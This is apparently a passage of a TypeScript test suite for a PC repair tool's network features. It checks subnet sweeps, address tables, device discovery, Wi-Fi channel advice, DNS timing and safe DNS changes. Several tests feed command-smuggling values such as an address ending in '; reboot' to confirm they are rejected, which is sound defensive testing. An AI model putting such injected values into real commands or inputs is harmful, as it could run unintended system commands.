    'OpenVPN TAP-Windows6': [{ address: '10.9.0.6', netmask: '255.255.255.0', family: 'IPv4', mac: '00:ff:12:34:56:78', internal: false, cidr: '10.9.0.6/24' }],
    NordLynx: [{ address: '10.5.0.2', netmask: '255.255.0.0', family: 'IPv4', mac: '00:00:00:00:00:00', internal: false, cidr: '10.5.0.2/16' }],
    utun3: [{ address: '172.20.1.4', netmask: '255.255.255.0', family: 'IPv4', mac: '', internal: false, cidr: '172.20.1.4/24' }],
  } as unknown as NodeJS.Dict<os.NetworkInterfaceInfo[]>;
  const vnets = N.localNets(vpnIfaces);
  const vplan = N.sweepPlan(vnets);
  assert(vnets.filter((n) => n.vpn).map((n) => n.iface).sort().join() === 'NordLynx,OpenVPN TAP-Windows6,utun3,wg0' && !vnets.find((n) => n.iface === 'Wi-Fi')!.vpn, `VPN interfaces not recognised: ${JSON.stringify(vnets.map((n) => [n.iface, n.vpn]))}`);
  assert(vplan.targets.length === 253 && vplan.targets.every((t) => t.startsWith('192.168.1.')) && vplan.notes.filter((n) => /looks like a VPN/.test(n)).length === 4, `a VPN network was swept: ${vplan.notes.join(' | ')}`);
  assert(!N.inLocalSubnet('10.8.0.5', vnets) && /not on this computer's local network/.test(N.portCheckProblem('10.9.0.1', [445], vnets) ?? '') && N.portCheckProblem('192.168.1.20', [445], vnets) === null, 'a device behind a VPN could be port-checked');
  assert(N.pingCommand('win32', '192.168.1.1').join(' ') === 'ping.exe -n 1 -w 700 192.168.1.1' && N.pingReplied('Reply from 192.168.1.1: bytes=32 time<1ms TTL=64') && !N.pingReplied('Reply from 192.168.1.10: Destination host unreachable.') && N.pingReplied('64 bytes from 10.0.0.1: icmp_seq=1 ttl=64 time=0.4 ms'), 'ping');
  let refused = false;
  try {
    N.pingCommand('linux', '1.1.1.1; reboot');
  } catch {
    refused = true;
  }
  assert(refused, 'ping took something that is not an address');

  // The address table on each system.
  const win = N.parseArp('Interface: 192.168.1.10 --- 0x5\r\n  Internet Address      Physical Address      Type\r\n  192.168.1.1           a0-04-60-12-34-56     dynamic\r\n  192.168.1.20          00-80-77-01-02-03     dynamisch\r\n  192.168.1.255         ff-ff-ff-ff-ff-ff     static\r\n  224.0.0.22            01-00-5e-00-00-16     static\r\n');
  assert(win.map((x) => `${x.ip}=${x.mac}`).join() === '192.168.1.1=A0:04:60:12:34:56,192.168.1.20=00:80:77:01:02:03', `Windows address table ${JSON.stringify(win)}`);
  const mac = N.parseArp('? (192.168.1.1) at a0:4:60:12:34:56 on en0 ifscope [ethernet]\n? (192.168.1.30) at (incomplete) on en0 ifscope [ethernet]\n');
  assert(mac.length === 1 && mac[0].mac === 'A0:04:60:12:34:56', 'Mac address table');
  const lin = N.parseArp('192.168.1.1 dev wlp2s0 lladdr a0:04:60:12:34:56 REACHABLE\n192.168.1.40 dev wlp2s0 FAILED\nfe80::1 dev wlp2s0 lladdr a0:04:60:12:34:56 router STALE\n');
  assert(lin.length === 1 && lin[0].ip === '192.168.1.1', 'Linux address table');

  // Makers from the address prefix.
  const oui = N.loadOui(path.join(__dirname, '..', '..', 'definitions'));
  assert(oui.makers.length >= 30 && /IEEE/.test(oui.source), 'the OUI list');
  assert(N.lookupOui('a0-04-60-12-34-56', oui).maker === 'Netgear' && N.lookupOui('00:80:77:01:02:03', oui).kind === 'printer' && N.lookupOui('B8:27:EB:00:00:01', oui).maker === 'Raspberry Pi', 'maker lookup');
  const rnd = N.lookupOui('DA:A1:19:00:00:01', oui);
  assert(rnd.randomized && rnd.maker === null && rnd.kind === 'phone', 'a private (made-up) address was given a maker');
  assert(N.lookupOui('12:34:56:78:9a:bc', oui).randomized && N.lookupOui('00:00:01:00:00:00', oui).maker === null && N.lookupOui('nonsense', oui).maker === null, 'unknown prefixes');
  const dupDir = fs.mkdtempSync(path.join(os.tmpdir(), 'mk-oui-'));
  fs.writeFileSync(path.join(dupDir, 'oui.json'), JSON.stringify({ note: '', source: '', makers: [{ name: 'A', kind: 'unknown', prefixes: ['00:11:22'] }, { name: 'B', kind: 'unknown', prefixes: ['00:11:22'] }] }));
  let dup = false;
  try {
    N.loadOui(dupDir);
  } catch {
    dup = true;
  }
  fs.rmSync(dupDir, { recursive: true, force: true });
  assert(dup, 'a prefix listed for two makers was accepted');

  // mDNS answers and UPnP.
  const ptr = (n: string) => Buffer.concat([...n.split('.').map((l) => Buffer.concat([Buffer.from([Buffer.byteLength(l)]), Buffer.from(l)])), Buffer.from([0])]);
  const srv = Buffer.concat([Buffer.from([0, 0, 0, 0, 2, 119]), ptr('printer.local')]);
  const txt = Buffer.concat([Buffer.from([22]), Buffer.from('ty=HP LaserJet Pro 404'), Buffer.from([7]), Buffer.from('note=Hi')]);
  const pkt = dnsAnswer([{ name: '_ipp._tcp.local', type: 12, data: ptr('Office Printer._ipp._tcp.local') }, { name: 'Office Printer._ipp._tcp.local', type: 33, data: srv }, { name: 'Office Printer._ipp._tcp.local', type: 16, data: txt }, { name: 'printer.local', type: 1, data: Buffer.from([192, 168, 1, 20]) }]);
  const recs = N.parseDnsPacket(pkt);
  assert(recs.length === 4 && (recs[1].data as { port: number }).port === 631, `mDNS records ${JSON.stringify(recs)}`);
  const byIp = N.mdnsByAddress(recs, new Map());
  const p20 = byIp.get('192.168.1.20')!;
  assert(p20 && p20.services.includes('_ipp._tcp') && p20.names.includes('Office Printer') && p20.model === 'HP LaserJet Pro 404', `mDNS by address ${JSON.stringify([...byIp])}`);
  assert(N.parseDnsPacket(Buffer.from([1, 2, 3])).length === 0 && N.parseDnsPacket(Buffer.alloc(40, 0xff)).length === 0, 'damaged packets');
  const q = N.mdnsQuery(['_ipp._tcp.local']);
  assert(q.readUInt16BE(4) === 1 && q.includes(Buffer.from('_ipp')), 'mDNS query');
  const ssdp = N.parseSsdp('HTTP/1.1 200 OK\r\nCACHE-CONTROL: max-age=1800\r\nLOCATION: http://192.168.1.1:5000/rootDesc.xml\r\nSERVER: Linux UPnP/1.0 MiniUPnPd/2.1\r\nST: urn:schemas-upnp-org:device:InternetGatewayDevice:1\r\n\r\n', '192.168.1.1');
  assert(ssdp && ssdp.location === 'http://192.168.1.1:5000/rootDesc.xml' && /InternetGatewayDevice/.test(ssdp.st), 'SSDP answer');
  const up = N.parseUpnpDescription('<root><device><deviceType>urn:schemas-upnp-org:device:MediaRenderer:1</deviceType><friendlyName>Living Room TV</friendlyName><manufacturer>Samsung &amp; Co</manufacturer><modelName>QN55</modelName></device></root>');
  assert(up.name === 'Living Room TV' && up.maker === 'Samsung & Co' && /MediaRenderer/.test(up.type), 'UPnP description');

  // What each device is.
  const devices = N.buildDevices({ arp: [...win, { ip: '192.168.1.30', mac: '44:19:B6:00:00:01' }, { ip: '192.168.1.40', mac: 'DA:A1:19:00:00:01' }], pinged: ['192.168.1.1', '192.168.1.20', '192.168.1.50'], mdns: byIp, ssdp: ssdp ? [ssdp] : [], upnp: new Map([['192.168.1.50', up]]), ports: new Map([['192.168.1.20', [9100, 631]], ['192.168.1.30', [554]]]), reverse: new Map([['192.168.1.1', 'router.lan']]), gateway: '192.168.1.1', self: ['192.168.1.10'], nets, oui });
  const kind = (ip: string) => devices.find((d) => d.ip === ip)?.kind;
  assert(devices[0].ip === '192.168.1.1' && devices[0].label === 'Router (Netgear)' && devices[0].names.includes('router'), `gateway ${JSON.stringify(devices[0])}`);
  assert(kind('192.168.1.10') === 'computer' && devices.find((d) => d.ip === '192.168.1.10')!.label === 'This computer', 'this computer');
  assert(kind('192.168.1.20') === 'printer' && kind('192.168.1.30') === 'camera' && kind('192.168.1.40') === 'phone' && kind('192.168.1.50') === 'tv', `kinds ${devices.map((d) => `${d.ip}:${d.kind}`)}`);
  assert(!N.buildDevices({ arp: [{ ip: '8.8.8.8', mac: '00:11:32:00:00:01' }], pinged: ['81.2.69.1'], mdns: new Map(), ssdp: [], upnp: new Map(), ports: new Map(), reverse: new Map(), gateway: null, self: [], nets, oui }).length, 'a device outside the local subnet was listed');

  // Wi-Fi on each system.
  const netsh = ['Interface name : Wi-Fi', 'There are 3 networks currently visible.', '', 'SSID 1 : HomeNet', '    Network type            : Infrastructure', '    Authentication          : WPA2-Personal', '    BSSID 1                 : a0:04:60:11:22:33', '         Signal             : 90%', '         Radio type         : 802.11n', '         Band               : 2.4 GHz', '         Channel            : 6', '         Connected Stations : 4', '         Channel Utilization: 30 (11 %)', '         Basic rates (Mbps) : 1 2 5.5 11', '    BSSID 2                 : a0:04:60:11:22:34', '         Signal             : 70%', '         Band               : 5 GHz', '         Channel            : 36', '', 'SSID 2 : Neighbour', '    BSSID 1                 : 14:cc:20:aa:bb:cc', '         Signal             : 80%', '         Kanal              : 6', '', 'SSID 3 : ', '    BSSID 1                 : 14:cc:20:aa:bb:cd', '         Signal             : 75%', '         Channel            : 5', '', 'SSID 4 : Far', '    BSSID 1                 : 14:cc:20:aa:bb:ce', '         Signal             : 20%', '         Channel            : 11'].join('\r\n');
  const w = N.parseNetsh(netsh, 'a0:04:60:11:22:33');
  assert(w.networks.length === 5 && w.networks[0].connected && w.networks[0].channel === 6 && w.networks[0].band === '2.4' && w.networks[1].band === '5' && w.networks[2].channel === 6 && w.networks[3].ssid === '', `netsh read as ${JSON.stringify(w.networks)}`);
  assert(N.parseNetsh('Network shell commands need location permission to access WLAN information. Turn on Location services ms-settings:privacy-location').locationNeeded, 'the location permission message was missed');
  const rep = N.analyseChannels(w.networks);
  assert(rep.best24 === 1 && /Set your router to channel 1 /.test(rep.advice) && /2 other networks/.test(rep.advice) && /or use 5 GHz/.test(rep.advice), `channel advice: ${rep.advice}`);
  assert(N.analyseChannels(w.networks.map((n) => ({ ...n, connected: false }))).advice.includes('channel 1, 6 or 11') && N.analyseChannels([]).advice.includes('No Wi-Fi'), 'advice with no connected network');
  const macJson = { SPAirPortDataType: [{ spairport_airport_interfaces: [{ _name: 'en0', spairport_current_network_information: { _name: 'HomeNet', spairport_network_channel: '149 (5GHz, 80MHz)', spairport_signal_noise: '-50 dBm / -90 dBm' }, spairport_airport_other_local_wireless_networks: [{ _name: 'Neighbour', spairport_network_channel: '6 (2GHz, 20MHz)', spairport_signal_noise: '-60 dBm / -92 dBm' }, { _name: 'Six', spairport_network_channel: 37, spairport_signal_noise: '-70 dBm / -92 dBm' }, { _name: 'SixE', spairport_network_channel: '37 (6GHz, 160MHz)' }] }] }] };
  const m = N.parseMacAirport(macJson);
  assert(m.length === 4 && m[0].connected && m[0].band === '5' && m[0].signal === 100 && m[1].band === '2.4' && m[1].signal === 80 && m[2].band === '5' && m[3].band === '6', `Mac Wi-Fi read as ${JSON.stringify(m)}`);
  assert(/has more room than 2\.4 GHz/.test(N.analyseChannels(m).advice), 'a 5 GHz connection was told to change channel');
  const nm = N.parseNmcliWifi('*:HomeNet:A0\\:04\\:60\\:11\\:22\\:33:6:2437 MHz:90\n :Neigh\\:bour:14\\:CC\\:20\\:AA\\:BB\\:CC:1:2412 MHz:60\n :Five:14\\:CC\\:20\\:AA\\:BB\\:CD:36:5180 MHz:50\n :SixE:14\\:CC\\:20\\:AA\\:BB\\:CE:5:5975 MHz:40\n');
  assert(nm.length === 4 && nm[0].connected && nm[0].bssid === 'A0:04:60:11:22:33' && nm[1].ssid === 'Neigh:bour' && nm[2].band === '5' && nm[3].band === '6', `nmcli read as ${JSON.stringify(nm)}`);

  // DNS timing, with a stand-in resolver and clock.
  let clock = 0;
  const delays: Record<string, number> = { '192.168.1.1': 45, '1.1.1.1': 9, '8.8.8.8': 14, '9.9.9.9': 20, '1.1.1.3': 11 };
  const lookup = async (server: string, name: string) => {
    if (server === '10.0.0.53' && /a/.test(name)) throw new Error('SERVFAIL');
    clock += delays[server] ?? 30;
    return ['1.2.3.4'];
  };
  const names = ['google.com', 'microsoft.com', 'apple.com', 'wikipedia.org', 'github.com'];
  const cur = await N.timeDns('192.168.1.1', 'Your router', names, lookup, () => clock);
  assert(cur.samples.length === 5 && cur.median === 45 && cur.failures === 0, `timing ${JSON.stringify(cur)}`);
  const pubs: N.DnsTiming[] = [];
  // One at a time: the stand-in clock is shared.
  for (const p of N.PUBLIC_DNS) pubs.push(await N.timeDns(p.servers[0], p.name, names, lookup, () => clock));
  assert(pubs[0].median === 9, 'public timing');
  const adv = N.dnsAdvice([cur], pubs);
  assert(adv.verdict === 'faster' && adv.suggest?.id === 'cloudflare' && /45 ms/.test(adv.text), `advice ${adv.text}`);
  const failing = await N.timeDns('10.0.0.53', 'Provider', names, lookup, () => clock);
  assert(failing.failures === 2 && N.dnsAdvice([failing], pubs).verdict === 'failing', 'failing DNS');
  delays['192.168.1.1'] = 12;
  assert(N.dnsAdvice([await N.timeDns('192.168.1.1', 'Your router', names, lookup, () => clock)], pubs).verdict === 'fine', 'a fast router was told to change');
  assert(N.median([5, 1, 3]) === 3 && N.median([1, 2, 3, 4]) === 3 && N.median([]) === null, 'median');
  const slow = await N.timeDns('x', 'x', ['a.com'], () => new Promise((r) => setTimeout(r, 300)), undefined, 100);
  assert(slow.failures === 1 && slow.samples.length === 0, 'a lookup over the limit was not counted as failed');

  // Gateways and DNS changes.
  assert(N.parseGateway('win32', '===\nActive Routes:\nNetwork Destination        Netmask          Gateway       Interface  Metric\n          0.0.0.0          0.0.0.0      192.168.1.1     192.168.1.10     35\n          0.0.0.0          0.0.0.0         10.0.0.1      10.20.30.40     25\n') === '10.0.0.1' && N.parseGateway('darwin', '   route to: default\ndestination: default\n    gateway: 192.168.1.1\n  interface: en0\n') === '192.168.1.1' && N.parseGateway('linux', 'default via 192.168.1.1 dev wlp2s0 proto dhcp metric 600\n') === '192.168.1.1', 'gateways');
  assert(N.macServiceFor('An asterisk (*) denotes that a network service is disabled.\n(1) Wi-Fi\n(Hardware Port: Wi-Fi, Device: en0)\n\n(2) Thunderbolt Bridge\n(Hardware Port: Thunderbolt Bridge, Device: bridge0)\n', 'en0') === 'Wi-Fi', 'Mac service name');
  const targets: N.DnsTarget[] = [{ kind: 'win', alias: 'Wi-Fi %USERNAME%', static: [] }, { kind: 'mac', service: "Ann's Wi-Fi", static: ['192.168.1.1'] }, { kind: 'nm', uuid: '0f3c8b9e-0d1c-4b6f-9c55-123456789abc', device: 'wlp2s0', name: 'Home', dns: '', ignoreAuto: 'no' }];
  const allow = loadAllowlist(path.join(__dirname, '..', '..', 'definitions'));
  for (const t of targets) {
    const set = N.dnsSetCommand(t, ['1.1.1.1', '1.0.0.1']);
    const rec: N.DnsChange = { id: 'x', when: '', platform: t.kind === 'win' ? 'win32' : t.kind === 'mac' ? 'darwin' : 'linux', title: 'x', target: t, set: ['1.1.1.1', '1.0.0.1'] };
    const undo = N.dnsUndoCommand(rec);
    for (const c of [set, undo]) {
      assert(c.literalArgs && c.admin && c.safety?.level === 'change' && safetyProblems(c).length === 0 && dangerProblems(c, allow.commands).length === 0, `${t.kind} DNS command safety: ${safetyProblems(c)} ${dangerProblems(c, allow.commands)}`);
    }
    assert(/CHANGED_SINCE_CHECK/.test(set.args.join(' ')) && /NOT_AS_MENDKIT_LEFT_IT/.test(undo.args.join(' ')), `${t.kind} DNS change does not check the setting first`);
    assert(/another computer/.test(N.dnsChangeProblems({ ...rec, computer: 'pc-one' }, rec.platform).join()), 'a DNS record from another computer was accepted');
    assert(N.dnsChangeProblems(rec, rec.platform).length === 0 && N.dnsChangeProblems({ ...rec, set: ['6.6.6.6'] }, rec.platform).length > 0 && N.dnsChangeProblems(rec, rec.platform === 'win32' ? 'linux' : 'win32').length > 0, `${t.kind} record checks`);
  }
  assert(N.dnsSetCommand(targets[0], ['1.1.1.1']).args[5].includes("'Wi-Fi %USERNAME%'"), 'adapter name not passed as written');
  assert(/-ResetServerAddresses/.test(N.dnsUndoCommand({ id: 'x', when: '', platform: 'win32', title: '', target: targets[0], set: ['1.1.1.1'] }).args[5]) && /setdnsservers 'Ann'\\''s Wi-Fi' '192\.168\.1\.1'/.test(N.dnsUndoCommand({ id: 'x', when: '', platform: 'darwin', title: '', target: targets[1], set: ['1.1.1.1'] }).args[1]), 'DNS undo puts back automatic or the old servers');
  let notListed = false;
  try {
    N.dnsSetCommand(targets[0], ['6.6.6.6']);
  } catch {
    notListed = true;
  }
  assert(notListed && N.dnsChangeProblems({ id: 'x', when: '', platform: 'linux', title: '', target: { kind: 'nm', uuid: 'x; reboot', device: 'a', name: '', dns: '', ignoreAuto: 'no' }, set: ['1.1.1.1'] }, 'linux').length > 0, 'DNS servers outside the list, or a tampered record, were accepted');
  // The remote access audit (used by the virus job) no longer takes a library whose name contains a product's.
  const { loadRemoteTools, matchScan } = require('../engine/remote');
  const rdefs = loadRemoteTools(path.join(__dirname, '..', '..', 'definitions'));
  const pk = (n: string) => ({ DisplayName: n, UninstallString: `pkg:apt:${n}` });
  const ids = matchScan({ programs: [pk('libsuitesparseconfig7'), pk('literate-tools'), pk('parsec'), pk('anydesk'), { DisplayName: 'com.parsecgaming.parsec', UninstallString: 'flatpak:user:com.parsecgaming.parsec' }, { DisplayName: 'Parsec', UninstallString: 'C:\\x\\uninst.exe' }], processes: [], services: [], files: [] }, rdefs).map((f: { id: string; installed: unknown[] }) => `${f.id}:${f.installed.length}`);
  assert(ids.join() === 'anydesk:1,parsec:3', `remote access matching on package names: ${ids}`);
  console.log('network tools: local subnets and sweep limits (never public or outside), address tables (3 systems), OUI makers and private addresses, mDNS, SSDP, UPnP, device kinds, Wi-Fi (netsh, Mac, nmcli) and channel advice, DNS timing and advice, DNS set and undo OK');
}

/** The screens pass the confirmation for these only from inside a question. */
function screenChecks(root: string): void {
  const ui = ['security.js', 'network.js', 'uninstall.js'].map((f) => fs.readFileSync(path.join(root, 'renderer', f), 'utf8')).join('\n');
  for (const call of ['virusRun(s.id, true', 'virusOfflineStart(true', 'virusAdwClean(true', 'virusClamQuarantine(files, true', 'remoteRemove(chosen.map((c) => c.id), true', 'hijackFix(chosen.map((p) => p.fd.id), true', 'signinReset(a.id, authId, pw.value, pw2.value, ack.checked, true', 'signinAddAdmin(name.value.trim(), full.value, authId, pw.value, pw2.value, true', 'signinAddedRemove(rec.id, true', 'netDnsSet(p.id, true', 'netDnsUndo(rec.id, true', 'uninstallRun(p.id, quiet.checked, true', 'uninstallClean(chosen.map((i) => i.id), true', 'uninstallPutback(rec.id, true']) {
    const at = ui.indexOf(`api.${call}`);
    assert(at >= 0, `the screen no longer calls api.${call}`);
    assert(/confirmFirst\(/.test(ui.slice(Math.max(0, at - 1200), at)), `api.${call} is not behind a question`);
  }
  // Password boxes are cleared after use and never kept anywhere else.
  assert((ui.match(/pw\.value = '';/g) ?? []).length >= 2 && !/localStorage[^\n]*pw/.test(ui), 'passwords left in the screen');
  console.log('screens: every change behind a question, password boxes cleared OK');
}

export async function securityTests(root: string): Promise<void> {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'mk-security-'));
  try {
    virusOrder();
    virusParsers();
    await virusSummaryTest(tmp);
    await signinTests();
    await networkTests();
    screenChecks(root);
    await uninstallTests(root);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
}

if (require.main === module) {
  securityTests(path.join(__dirname, '..', '..')).catch((e) => {
    console.error(e);
    process.exit(1);
  });
}
